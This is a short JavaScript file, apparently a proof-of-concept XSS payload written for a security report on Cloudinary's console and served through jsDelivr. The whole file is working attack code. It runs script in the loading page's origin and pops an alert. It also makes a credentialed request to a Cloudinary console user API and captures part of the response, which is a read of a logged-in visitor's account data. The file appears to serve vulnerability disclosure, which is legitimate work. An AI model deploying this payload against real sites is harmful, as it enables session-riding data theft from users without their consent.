/*
 * Authorized-use PoC payload only.
 * This file is served through jsDelivr's /gh/ namespace purely to demonstrate
 * script execution in the origin of a page that loads it. Do not use it against
 * any system you are not explicitly authorized to test.
 */
(function () {
  "use strict";

  window.__CLD_XSS__ = {
    origin: location.origin,
    href: location.href,
    at: new Date().toISOString()
  };
  document.title = "XSS on " + location.origin;

  /*
   * Optional second half: credentialed, same-site cross-origin read.
   * Adjust the path to match the exact request proven in the report.
   * Fails harmlessly when the visitor has no console session.
   */
  fetch("https://gw.console.cloudinary.com/console/api/v1/user", {
    credentials: "include"
  })
    .then(function (r) {
      return r.text().then(function (t) {
        return { status: r.status, body: t.slice(0, 2000) };
      });
    })
    .then(function (res) {
      window.__CLD_CONSOLE__ = res;
    })
    .catch(function (e) {
      window.__CLD_CONSOLE_ERROR__ = String(e);
    });

  alert("XSS on " + location.origin + "\n" + document.domain);
})();
